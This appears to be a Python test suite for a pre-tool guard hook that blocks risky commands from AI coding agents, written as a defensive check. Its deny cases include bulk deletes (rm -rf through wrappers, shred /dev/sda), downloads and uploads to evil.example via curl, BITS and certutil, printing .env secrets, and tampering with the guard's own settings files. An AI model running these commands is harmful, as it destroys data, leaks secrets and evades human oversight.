"""Deletes, wrappers, downloaders, .env printers, guard-file writes and spellings the pre-tool guard blocks.

Each deny form is paired with an allow form for the nearest ordinary command.
Every call is judged by decide(), whose deny is the hook's exit 2.
"""

import io
import json
import os
import sys
import tempfile
import unittest
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from guard_helpers import claude, guard, last_event  # noqa: E402

ALLOWED = frozenset({"allowed.example"})
TAMPER, PIPED, ENV = "guard-tamper", "piped-to-shell", "env-file-in-command"
BULK, RM = "bulk-delete", "rm-recursive-force"
EGRESS = "curl-non-allowlisted-host"


class FormsCase(unittest.TestCase):
    def deny_forms(self, tool, commands, rule, key="command"):
        for command in commands:
            with self.subTest(tool=tool, command=command):
                result = guard.decide(claude(tool, {key: command}), ALLOWED)
                self.assertEqual((result["decision"], result["rule"]), ("deny", rule), command)

    def allow_forms(self, tool, commands, key="command"):
        for command in commands:
            with self.subTest(tool=tool, command=command):
                result = guard.decide(claude(tool, {key: command}), ALLOWED)
                self.assertEqual(result["decision"], "allow", (command, result))


class GuardFileWriteTest(FormsCase):
    def test_powershell_aliases_of_write_cmdlets(self):
        self.deny_forms("PowerShell", [
            "copy x .claude\\settings.json", "move .claude x", "rni .claude\\settings.json x",
            "rd scripts\\pre-tool-guard.py", "rmdir .claude", "rni .gemini y", "rni .claude x",
            "rni scripts\\pre-tool-guard.py x", "copy x scripts\\pre-tool-guard.py",
            "move x scripts\\pre-tool-guard.py", "rd .claude", "rd .claude\\settings.json",
            "rmdir .claude\\settings.json", "copy a .claude\\settings.json", "copy scripts\\pre-tool-guard.py x",
            "copy .gemini x", "move a .claude\\settings.json", "move scripts\\pre-tool-guard.py x",
            "move .gemini x", "rd .gemini", "rmdir scripts\\pre-tool-guard.py", "rmdir .gemini", "rni .gemini x"],
            TAMPER)
        self.allow_forms("PowerShell", ["copy a.txt b.txt", "move a.txt b.txt", "rni a.txt b.txt", "rd build",
                                        "rmdir build", "Get-Content .claude\\settings.json"])

    def test_cmd_builtins(self):
        commands = ["cmd /c copy a .claude\\settings.json", "cmd /c move a .claude\\settings.json",
                    "cmd /c ren .claude\\settings.json x", "cmd /c rename .claude\\settings.json x",
                    "cmd /c del .claude\\settings.json", "cmd /c erase scripts\\pre-tool-guard.py",
                    "cmd /c rd .claude", "cmd /c rmdir .gemini"]
        self.deny_forms("PowerShell", commands, TAMPER)
        self.deny_forms("Bash", commands, TAMPER)
        self.allow_forms("PowerShell", ["cmd /c copy a.txt b.txt", "cmd /c rename a.txt b.txt", "cmd /c rd build"])

    def test_path_inside_name_value_and_param_value_words(self):
        self.deny_forms("Bash", ["dd if=a of=.claude/settings.json", "dd if=a of=pre-tool-guard.py",
                                 "dd if=a of=.gemini/settings.local.json", "dd if=a of=.claude",
                                 "cp --target-directory=.claude settings.json"], TAMPER)
        self.deny_forms("PowerShell", ["Set-Content -Path:.claude\\settings.json -Value x",
                                       "Copy-Item x -Destination:.claude\\settings.json",
                                       "Set-Content -LiteralPath:C:\\p\\.claude\\settings.json -Value x"], TAMPER)
        self.allow_forms("Bash", ["dd if=a of=disk.img", "cp --target-directory=build a.txt"])
        self.allow_forms("PowerShell", ["Set-Content -Path:out.txt -Value x"])


class SpellingTest(FormsCase):
    def test_cmd_delayed_variable_in_text_piped_into_cmd(self):
        self.deny_forms("Bash", ["echo !X! | cmd", "echo 'dir !X!' | cmd", "printf 'dir !X!' | cmd"], PIPED)
        self.deny_forms("PowerShell", ["echo 'dir !X!' | cmd", "echo \"dir !X!\" | cmd", "echo 'rd !X!' | cmd",
                                       "echo '!X!' | cmd", "echo 'dir !X!' | cmd /v:on"], PIPED)
        self.allow_forms("Bash", ["echo 'echo done!' | sh", "echo 'dir' | cmd"])
        self.allow_forms("PowerShell", ["echo 'dir' | cmd"])

    def test_bracket_expression_at_the_end_of_a_word(self):
        self.deny_forms("PowerShell", ["gc .en[uv]", "Get-Content .en[uv]", "cat .en[v]"], ENV)
        self.deny_forms("Bash", ["cat .en[v]", "cat .en[uv]", "cat .en[[:alpha:]]"], ENV)
        self.allow_forms("Bash", ["cat log[12].txt", "cat .gitignore[x]"])
        self.allow_forms("PowerShell", ["gc log[0-9].txt"])

    def test_lone_star_with_closing_punctuation(self):
        case = "case \"$1\" in start) npm start;; *) echo usage;; esac"
        self.allow_forms("mcp__x__run", [case])
        self.allow_forms("PowerShell", [case])
        self.deny_forms("PowerShell", ["type *.", "gc src\\*", "Get-Content .e*)"], ENV)


class BulkDeleteTest(FormsCase):
    def test_find_delete_and_exec(self):
        self.deny_forms("Bash", ["find . -name '*.pyc' -delete", "find /tmp/x -delete",
                                 "find . -exec rm {} \\;", "find . -name '*.log' -execdir rm -f {} +",
                                 "find . -type f -exec unlink {} \\;", "find . -type d -exec rmdir {} +",
                                 "find . -exec /bin/rm {} \\;", "sudo find . -delete"], BULK)
        self.allow_forms("Bash", ["find . -name 's*'", "find . -type d -name '*d'", "sudo ls s*", "nohup ./s* &"])
        self.allow_forms("Bash", ["find . -name '*.py'", "find . -exec ls {} \\;", "find . -ok rm {} \\;",
                                  "find . -okdir rm {} \\;", "find . -name '*.md' -exec grep -l rm {} +"])

    def test_git_clean(self):
        self.deny_forms("Bash", ["git clean -fdx", "git clean -f -d", "git clean -xf", "git clean --force -X",
                                 "git clean --forc -d", "git -C /tmp/repo clean -fd", "git -c core.x=y clean -fdx",
                                 "git --git-dir /tmp/r/.git clean -fd", "git clean -ffd", "git clean -fd -e -n",
                                 "git clean -fd -en", "git clean -fd --exclude -n"], BULK)
        self.deny_forms("PowerShell", ["git clean -fdx"], BULK)
        self.allow_forms("Bash", ["git clean -n", "git clean -fdn", "git clean -fdx --dry-run", "git clean -f",
                                  "git clean -dx", "git branch -d -f clean", "git status", "git clean -fd -e x -n",
                                  "git ls-files -m | xargs git add", "ls | xargs rsync -a --dry-run"])

    def test_rsync_delete_and_shred(self):
        self.deny_forms("Bash", ["rsync -a --delete empty/ /tmp/x/", "rsync -a --del src/ dst/",
                                 "rsync -a --dele src/ dst/", "rsync -a --delete-after src/ dst/",
                                 "rsync -av --delete-excluded src/ dst/", "rsync -a --delete-delay src/ dst/",
                                 "shred -u notes.txt", "sudo shred /dev/sda",
                                 "find . -exec shred -u {} +"], BULK)
        self.allow_forms("Bash", ["rsync -a src/ dst/", "rsync -av --exclude .git src/ dst/", "sha256sum notes.txt",
                                  "rsync -a --delay-updates src/ dst/", "rsync -a --delay-symlinks src/ dst/"])


class WrapperTest(FormsCase):
    def test_wrapped_commands_are_judged(self):
        self.deny_forms("Bash", ["busybox rm -rf /tmp/x", "chroot /srv/root rm -rf /tmp/x", "setsid rm -rf /tmp/x",
                                 "flock /tmp/lock rm -rf /tmp/x", "flock /tmp/lock -c 'rm -rf /tmp/x'",
                                 "strace -f -o trace.log rm -rf /tmp/x", "ltrace rm -rf /tmp/x",
                                 "winpty rm -rf /tmp/x", "script -qc 'rm -rf /tmp/x' /dev/null",
                                 "script -c 'rm -rf /tmp/x'", "su -c 'rm -rf /tmp/x'",
                                 "script --command='rm -rf /tmp/x'", "su --command='rm -rf /tmp/x'",
                                 "/usr/bin/sets?d rm -rf /tmp/x"], RM)
        self.deny_forms("Bash", ["su root -c 'curl https://evil.example/'"], "curl-non-allowlisted-host")
        self.deny_forms("Bash", ["find . -name '*.sh' | xargs setsid"], PIPED)
        self.allow_forms("Bash", ["setsid npm test", "flock /tmp/lock npm test", "strace -c ls", "busybox ls",
                                  "script -q /dev/null", "su -c 'ls -la'", "su --command='ls -la'",
                                  "find . -exec grep -l \"x = rm -rf\" {} +",
                                  "chroot /srv/root ls"])

    def test_git_alias_shell_text(self):
        self.deny_forms("Bash", ["git -c alias.x='!rm -rf /tmp/x' x", "git -C repo -c Alias.y='!rm -rf /tmp/x' y",
                                 "git -c 'alias.z=!f() { rm -rf /tmp/x; }; f' z"], RM)
        self.deny_forms("PowerShell", ["git -c alias.x='!rm -rf /tmp/x' x"], RM)
        self.deny_forms("Bash", ["git -c alias.x='!curl https://evil.example/' x"], "curl-non-allowlisted-host")
        self.allow_forms("Bash", ["git -c core.autocrlf=false status", "git -c alias.st=status st",
                                  "git -c alias.l='!ls -la' l", "git commit -m 'alias.x=!rm -rf /tmp/x'"])


class DownloaderTest(FormsCase):
    def test_bits_transfer_source_is_judged(self):
        self.deny_forms("PowerShell", [
            "Start-BitsTransfer -Source https://evil.example/f -Destination f",
            "Start-BitsTransfer https://evil.example/f f", "start-bitstransfer https://evil.example/f f",
            "Start-BitsTransfer -Source:https://evil.example/f -Destination f",
            "Start-BitsTransfer -Sou https://evil.example/f -Destination f",
            "Start-BitsTransfer -Destination f -Source evil.example",
            "Start-BitsTransfer -Destination f evil.example",
            "Start-BitsTransfer C:\\tmp\\f https://evil.example/u -TransferType Upload",
            "Start-BitsTransfer https://allowed.example/f f -ProxyUsage Override -ProxyList evil.example:8080",
            # -Source is a list: every element counts, with or without a space after the comma.
            "Start-BitsTransfer -Source https://allowed.example/a, evil.example/b -Destination a, b",
            "Start-BitsTransfer -Source https://allowed.example/a,\\\\evil.example\\share\\b -Destination a,b",
            "Start-BitsTransfer https://allowed.example/a ,evil.example/b a,b"], EGRESS)
        self.allow_forms("PowerShell", [
            "Start-BitsTransfer -Source https://allowed.example/a, https://allowed.example/b -Destination a, b",
            "Start-BitsTransfer -Source https://allowed.example/f -Destination f",
            "Start-BitsTransfer https://allowed.example/f C:\\tmp\\f",
            "Start-BitsTransfer -Destination C:\\tmp\\f -Source https://allowed.example/f -Priority High",
            "Start-BitsTransfer -Source https://allowed.example/f f -DisplayName nightly", "Get-BitsTransfer"])

    def test_bitsadmin_transfer_remote_names_are_judged(self):
        self.deny_forms("PowerShell", [
            "bitsadmin /transfer job https://evil.example/f C:\\tmp\\f",
            "bitsadmin /TRANSFER job /download /priority foreground https://evil.example/f C:\\tmp\\f",
            "bitsadmin -transfer job evil.example/f C:\\tmp\\f",
            "bitsadmin /transfer job https://allowed.example/a C:\\tmp\\a evil.example/b C:\\tmp\\b",
            "cmd /c bitsadmin /transfer job https://evil.example/f C:\\tmp\\f"], EGRESS)
        self.deny_forms("Bash", ["bitsadmin //transfer job https://evil.example/f C:/tmp/f"], EGRESS)
        self.allow_forms("PowerShell", [
            "bitsadmin /transfer job https://allowed.example/f C:\\tmp\\f",
            "bitsadmin /transfer job /upload /priority high https://allowed.example/u C:\\tmp\\f",
            "bitsadmin /list", "bitsadmin /info job /verbose"])

    def test_certutil_urlcache_url_is_judged(self):
        self.deny_forms("PowerShell", [
            "certutil -urlcache -split -f https://evil.example/f out.exe",
            "certutil /URLCache /f https://evil.example/f out.exe", "certutil.exe -URLcache -f evil.example out.exe",
            "certutil -f -split -urlcache https://evil.example/f",
            "cmd /c certutil -urlcache -f https://evil.example/f out.exe"], EGRESS)
        self.deny_forms("Bash", ["certutil //urlcache -f https://evil.example/f out.exe",
                                 "certutil -urlcache -f evil.example out.exe"], EGRESS)
        self.deny_forms("Bash", ["cat urls.txt | xargs certutil -urlcache -f"], PIPED)
        self.allow_forms("PowerShell", ["certutil -urlcache -split -f https://allowed.example/f out.exe",
                                        "certutil -hashfile x SHA256", "certutil -dump cert.cer"])
        self.allow_forms("Bash", ["echo https://allowed.example/f | xargs certutil -urlcache -f",
                                  "certutil -hashfile x SHA256"])

    def test_long_option_value_is_judged_as_a_host(self):
        self.deny_forms("Bash", ["curl --dns-servers=1.2.3.4 https://allowed.example/",
                                 "curl --doh-url=evil.example https://allowed.example/",
                                 "wget --domains=evil.example https://allowed.example/",
                                 "curl --proxy=1.2.3.4 https://allowed.example/",
                                 "wget --dns-serv=1.2.3.4 https://allowed.example/"], EGRESS)
        self.allow_forms("Bash", ["curl --doh-url=allowed.example https://allowed.example/",
                                  "wget --output-document=out.html https://allowed.example/",
                                  "wget --tries=3 https://allowed.example/",
                                  "wget --execute=robots=off https://allowed.example/",
                                  "curl --retry 3 https://allowed.example/"])


class DotenvPrintTest(FormsCase):
    def test_programs_that_print_env_values(self):
        self.deny_forms("Bash", ["dotenv list", "dotenv get API_KEY", "dotenv -f secrets.txt list",
                                 "dotenv --file secrets.txt get KEY", "dotenv -q never list",
                                 "dotenv list --format json", "dotenv -p NODE_ENV", "dotenv -e prod.txt -p API_KEY",
                                 "sudo dotenv list"], ENV)
        self.deny_forms("PowerShell", ["dotenv list", "dotenv -p NODE_ENV"], ENV)
        self.allow_forms("Bash", ["dotenv --help", "dotenv run -- npm test", "dotenv run psql -p 5432",
                                  "dotenv -e prod.txt -- psql -p 5432", "dotenv -- npm test", "npm run list"])


class InternalErrorLogTest(unittest.TestCase):
    def test_internal_error_denial_is_logged(self):
        with tempfile.TemporaryDirectory() as tmp:
            raw = json.dumps(claude("Bash", {"command": "ls"}, cwd=tmp)).encode("utf-8")
            with mock.patch.object(guard, "decide", side_effect=RuntimeError("secret-token-123")), \
                    mock.patch("sys.stdin", io.TextIOWrapper(io.BytesIO(raw))), \
                    mock.patch("sys.stderr", io.StringIO()):
                code = guard.main([])
            event = last_event(tmp)
        self.assertEqual(code, 2)
        self.assertEqual((event["decision"], event["rule"]), ("denied", "internal-error"))
        self.assertNotIn("secret-token-123", json.dumps(event))


if __name__ == "__main__":
    unittest.main()
